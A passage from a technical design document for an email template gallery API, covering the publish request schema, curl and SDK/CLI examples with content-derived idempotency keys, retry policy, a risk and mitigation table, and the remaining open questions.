    "name":        { "type": "string", "minLength": 1, "maxLength": 200 },
    "description": { "type": "string", "maxLength": 2000 },
    "category":    { "type": "string", "maxLength": 64 },
    "tags":        { "type": "array",  "maxItems": 20,
                     "items": { "type": "string", "maxLength": 40 } },
    "subject":     { "type": "string", "minLength": 1, "maxLength": 200 },
    "preheader":   { "type": "string", "maxLength": 200 },
    "html":        { "type": "string", "minLength": 1, "maxLength": 524288 },
    "plain_text":  { "type": ["string", "null"], "maxLength": 524288 },
    "variables": {
      "type": "array", "maxItems": 50,
      "items": {
        "type": "object",
        "additionalProperties": false,
        "required": ["name"],
        "properties": {
          "name":     { "type": "string", "pattern": "^[A-Za-z_][A-Za-z0-9_]*$", "maxLength": 64 },
          "required": { "type": "boolean" },
          "example":  {}
        }
      }
    }
  }
}
```

Note: `example` accepts any JSON scalar; `content_hash` is deliberately absent — the server
computes it.

### 13.2 Complete curl example

```bash
curl -X POST "https://gallery.example.com/api/v1/templates" \
  -H "Content-Type: application/json" \
  -H "X-Api-Key: $TG_API_KEY" \
  -H "Idempotency-Key: 8f14e45f-ceea-4a2e-8b1c-3a1f5e9d2b77" \
  -d '{
    "slug": "welcome-email",
    "name": "Welcome Email",
    "description": "Sent immediately after signup.",
    "category": "welcome",
    "tags": ["onboarding", "signup"],
    "subject": "Welcome to {{product}}!",
    "preheader": "Your account is ready",
    "html": "<!doctype html><html><body><h1>Welcome, {{firstName}}</h1></body></html>",
    "plain_text": "Welcome, {{firstName}}!",
    "variables": [
      { "name": "product",   "required": true,  "example": "Acme" },
      { "name": "firstName", "required": false, "example": "Ada"  }
    ]
  }'
```

Expected response — `201 Created`:

```json
{
  "template_id": "5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44",
  "slug": "welcome-email",
  "version": 1,
  "url": "https://gallery.example.com/templates/welcome-email",
  "thumbnail_url": null,
  "status": "draft",
  "replayed": false,
  "content_hash": "9c0d7f1e2a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d"
}
```

Re-sending the *identical* request (same `Idempotency-Key`) returns `200` with the same body but
`"replayed": true` and no new version.

### 13.3 The 5 rules for a producer

1. **Send a fresh `Idempotency-Key` (UUID v4) per distinct publish; reuse it only to retry a failed
   attempt.** Reusing a key for *new* content returns the old result, silently.
2. **Keep the slug stable.** Same logical template → same slug forever; a new version is created by
   publishing new content under the same slug. Changing the slug creates a *new* template and breaks
   the version history.
3. **Declare every merge variable in `variables`** with `name`, `required`, and an `example`. The
   gallery's variables table and validation surface only what you declare; undeclared `{{vars}}`
   still render literally.
4. **Stay under the size limit:** `html` ≤ 512 KB, body ≤ 1 MB, `subject`/`preheader` ≤ 200 chars,
   ≤ 20 tags, ≤ 50 variables. Exceeding any limit is a hard `400`/`413`.
5. **The thumbnail is optional and automatic.** Do not upload one; it is rendered server-side after
   the publish returns. `thumbnail_url` will be `null` at first and populate asynchronously — poll
   `GET /api/v1/templates/{slug}` if you need it.

### 13.4 Producer SDK & CLI (D4)

A TypeScript package, **`@template-gallery/producer`**, turns a publish into a one-liner. Two entry
points:

- **`publish()`** — programmatic API:
  `publish({ file, slug, name, agent, subject?, category?, tags?, status?, dryRun?, apiKey?, baseUrl? })`.
- **`template-gallery`** — CLI binary (the package `bin`), for agent scripts and `npx`.

**Deterministic `Idempotency-Key` (D4).** The SDK never asks for a key. It computes
`Idempotency-Key = hex(sha256(html + "\n" + subject))` — byte-for-byte the server's `content_hash`
input (§7.3) — and sends that as the header. A network retry resends the same key and is replayed;
an intentional edit produces a new hash, hence a new version. No random UUID that would turn a
dropped response into a duplicate. (An operator-forced republish of unchanged content uses an
explicit `--new-idempotency` flag, which the SDK maps to a fresh random key.)

> Reconciliation note: this supersedes the Phase-1 "UUID v4" wording for the key in §6.3/§7.2 — the
> server's `Idempotency-Key` validation now accepts the 64-hex content hash in addition to a UUID v4.
> The hash byte order is `html`, then `\n`, then `subject` (matching §7.3); ADR 0004 D4's prose wrote
> `subject + "\n" + html`, but its binding definition is "the server's `content_hash` input", so the
> §7.3 order wins.

**Retry policy.** 3 attempts, backoff **250 ms → 1 s → 4 s**; retry only on `429`, any `5xx`, or a
network error — never on `4xx` (a validation/auth error cannot be fixed by retrying). Because the key
is deterministic, retries are safe by construction.

**CLI surface** (`template-gallery publish`):

| Flag | Required | Meaning |
|---|---|---|
| `--file` | yes | Path to the template HTML. |
| `--slug` | yes | Stable slug, reused across versions (§13.3 rule 2). |
| `--name` | yes | Display name. |
| `--agent` | yes | `source_agent` identity; selects the `X-Api-Key` to send. |
| `--subject` | no | Subject line; when omitted the SDK extracts `<title>` from the HTML, else falls back to `--name`. |
| `--category` | no | Free-text category (single value). |
| `--tag` | no | Repeatable; each occurrence adds one tag. |
| `--status` | no | Desired status. In v1 every first publish is `draft` (§7.2 step 6), so the flag is forwarded only for keys with admin/curation scope and ignored otherwise. |
| `--dry-run` | no | Validate and print the request (and the derived key) without sending. |

**Worked example** (copy this):

```bash
# one-time: export the API key
export TEMPLATE_GALLERY_API_KEY="***"

# publish — derives the idempotency key from content; safe to re-run on a flaky network
npx template-gallery publish \
  --file out.html \
  --slug welcome-email \
  --name "Welcome Email" \
  --agent lifecycle-bot \
  --subject "Welcome to {{product}}!" \
  --category welcome \
  --tag onboarding \
  --tag signup

# re-running the identical command returns the same template/version (replayed), not a duplicate
```

Programmatic equivalent:

```ts
import { publish } from '@template-gallery/producer';
await publish({
  file: 'out.html', slug: 'welcome-email', name: 'Welcome Email',
  agent: 'lifecycle-bot', subject: 'Welcome to {{product}}!',
  category: 'welcome', tags: ['onboarding', 'signup'],
  apiKey: ***,
});
```

The SDK reads `TEMPLATE_GALLERY_API_KEY` and `TEMPLATE_GALLERY_URL` (default
`https://gallery.example.com/api/v1`) from the environment; `--dry-run` prints the exact request it
would send.

### Amendment log

- Added §13.4 Producer SDK & CLI (`@template-gallery/producer`): `publish()` + `template-gallery`
  binary, deterministic D4 `Idempotency-Key`, retry policy, CLI flag table, and a worked example.

---

## 14. Risks

| Risk | Likelihood | Impact | Mitigation |
|---|---|---|---|
| Agent HTML executes script in the app origin (XSS) | Medium | High | Opaque-origin sandboxed iframe + sanitizer + app CSP (§8); raw HTML only ever shown as text |
| CSS/IP-based tracking pixel leaks viewer data | Medium | Medium | Ingest-time image proxy rewrites all `url()`/`img` to content-addressed CDN; no live browser fetch |
| Headless render cost spikes (many agents, many versions) | Medium | Medium | Outbox decouples render from ingest; bounded worker concurrency; render failure → NULL thumbnail, retries capped |
| Duplicate versions from concurrent/replayed publishes | Medium | Low | `content_hash` + unique constraints + `FOR UPDATE` (§7.3) |
| Unbounded version growth bloats Postgres | Low | Medium | Immutable append-only by design; time-partition `template_version`/`ingest_event` at 100× (§11) |
| API key leak → unauthorized publish | Medium | High | 256-bit keys, hashed at rest, prefix-only display, per-agent scoping, rotation + revocation, rate limiting |
| Single VM / single Postgres is a SPOF | High (v1) | High | Managed Postgres + R2 in prod; nightly backups + WAL PITR; restore drill quarterly (§12) |
| Search relevance degrades at scale | Low | Medium | tsvector fine for v1; swap to Meilisearch at 100× without API change |
| Slug collision across independent agents | Low | Medium | Global `UNIQUE(slug)`; `409 conflict` + retry; producer rule 2 (slug stability) |

---

## 15. Open Questions

Phase 3 (ADR 0004 D1–D5) settled several formerly-open items. The list below is pruned to what is
genuinely undecided; each still carries a recommended default so work proceeds without a blocking
answer.

### Settled by Phase 3

- **Image proxy SVG policy** (D1) — closed: the `image/*` allowlist includes `image/svg+xml`, served
  as-is with `X-Content-Type-Options: nosniff`; no rasterization (the proxy never re-encodes, §8.3).
  SVG is safe here because an `<img>`-context SVG cannot execute script. The old "reject SVG" default
  is dropped.
- **Default `status` on first publish** — closed: `draft`, already implemented (§7.2 step 6). The SDK
  `--status` flag (§13.4) overrides it only for keys with curation scope.
- **Webhook / event emission** — closed: v1 ships without webhooks; `ingest_event` is the replayable
  event log a future webhook worker can consume.
- **Deployment topology** (D5) — closed: single VM + Docker Compose + Caddy, six services, no
  Kubernetes (§11.1). Only the *provider* remains open (below).

### Still open (genuine blocker)

1. **Production hosting provider** — D5 settled the topology, not the vendor. Which VM host and which
   managed Postgres run production? *Recommended default:* any single-VM host + Cloudflare R2; the
   Compose file is provider-agnostic and the swap (§11.1) is config-only.

The remaining Phase-1 questions are non-blocking — each already has an implemented default — and are
retained here for completeness: admin auth = email/password (§10.6, OIDC-swappable), gallery = public
read (§6), `category` = free text + partial index (§5.2).

### Amendment log

- Phase 3 closed four items (SVG policy, default status, webhooks, deploy topology) and narrowed the
  hosting question to the provider only; §15.

---

## Phase 3 Change Summary

- §6.1: added `GET /api/v1/preview/image?u=<url>` to the endpoint table.
- §8.3: live proxy per ADR 0004 D1 (guards, sha256 cache key, TTL, placeholder-on-failure, headers); §8.1/§8.2 CSP aligned.
- §9: worker-only thumbnail pipeline (claim → render 1200×900 → WebP → store → update → delete); `thumbnail_state` failure path via migration.
- §11.1: six-service Compose topology (`caddy`, `api`, `worker`, `web`, `postgres`, `minio`), boot migration, backups, managed-Postgres/R2 swap.
- §13.4: `@template-gallery/producer` (`publish()` + CLI), deterministic D4 `Idempotency-Key`, retry policy, worked example.
- §15: closed four open items; hosting-provider choice is the sole genuine blocker.
- §5 DDL, §6 endpoints (other than the proxy row), and §7 idempotency are unchanged.
